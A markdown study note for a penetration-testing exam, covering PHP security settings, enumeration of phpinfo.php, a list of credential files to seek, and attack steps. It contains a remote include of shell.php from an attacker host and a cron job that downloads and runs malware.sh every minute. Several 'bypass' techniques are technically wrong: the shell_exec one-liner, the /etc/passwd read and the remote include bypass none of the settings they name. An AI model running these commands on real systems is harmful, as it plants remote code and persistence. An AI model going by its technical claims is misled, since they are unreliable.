```markdown
---
tags:
  - cpts
  - penetration-testing
  - php-security
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# PHP Security

> **🎯 Objective:** Understand and exploit common PHP security configurations.

---

## 📋 Overview

PHP is a widely-used server-side scripting language. This section covers the exploitation of common PHP security misconfigurations such as `disable_functions`, `open_basedir`, and `allow_url_include`.

**Key Concepts:**
- disable_functions
- open_basedir
- allow_url_include
- Container isolation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-php-version <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -s http://<TARGET_IP>/phpinfo.php | grep "disable_functions"
curl -s http://<TARGET_IP>/phpinfo.php | grep "open_basedir"
curl -s http://<TARGET_IP>/phpinfo.php | grep "allow_url_include"
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| `disable_functions` misconfiguration | Allows execution of restricted PHP functions | High |
| `open_basedir` bypass | Enables file access outside the specified directory | Medium |
| `allow_url_include=Off` bypass | Allows inclusion of remote files | Low |

### Misconfiguration Checklist
- [ ] Check for `disable_functions`
- [ ] Verify `open_basedir` restrictions
- [ ] Confirm `allow_url_include` setting

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Bypassing `disable_functions`

```bash
php -r 'echo shell_exec("whoami");'
```

### Attack Vector 2: Bypassing `open_basedir`

```bash
<?php echo file_get_contents("/etc/passwd"); ?>
```

### Attack Vector 3: Bypassing `allow_url_include=Off`

```bash
<?php include "http://<ATTACKER_IP>/shell.php"; ?>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami && id
sudo -l
find / -name "*.sh" -exec grep -iE 'root|sudo' {} \;
```

### Persistence & Lateral Movement
```bash
crontab -e
echo "* * * * * wget http://<ATTACKER_IP>/malware.sh -O /tmp/malware.sh && chmod +x /tmp/malware.sh && /tmp/malware.sh" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
PHP Security -> disable_functions -> Bypass Techniques
    |
disable_functions -> shell_exec, system, exec
    |
open_basedir -> file_get_contents, include, require
    |
allow_url_include=Off -> Remote File Inclusion (RFI)
```

> [!SUCCESS] PHP Security Rule of Thumb
> Always check for `phpinfo.php` to identify security misconfigurations.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Bypassing `disable_functions` | Monitor for unusual function calls | Harden `disable_functions` settings |
| Bypassing `open_basedir` | File integrity monitoring | Restrict file access with proper directory permissions |
| Bypassing `allow_url_include=Off` | Network traffic analysis | Disable remote file inclusion |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Check for `phpinfo.php` to identify security misconfigurations.
> 2. Use `disable_functions`, `open_basedir`, and `allow_url_include=Off` settings effectively.
> 3. Monitor for unusual PHP function calls and file access patterns.

---

## 🔗 Related Topics

- [[PHP Misconfiguration]]
- [[Container Isolation]]
- [[File Inclusion]]

---

## 🧪 Practice

- [ ] HTB Room: PHP Security
- [ ] CTF Challenge: Bypassing `disable_functions`
- [ ] Reproduce exploit manually without tools
```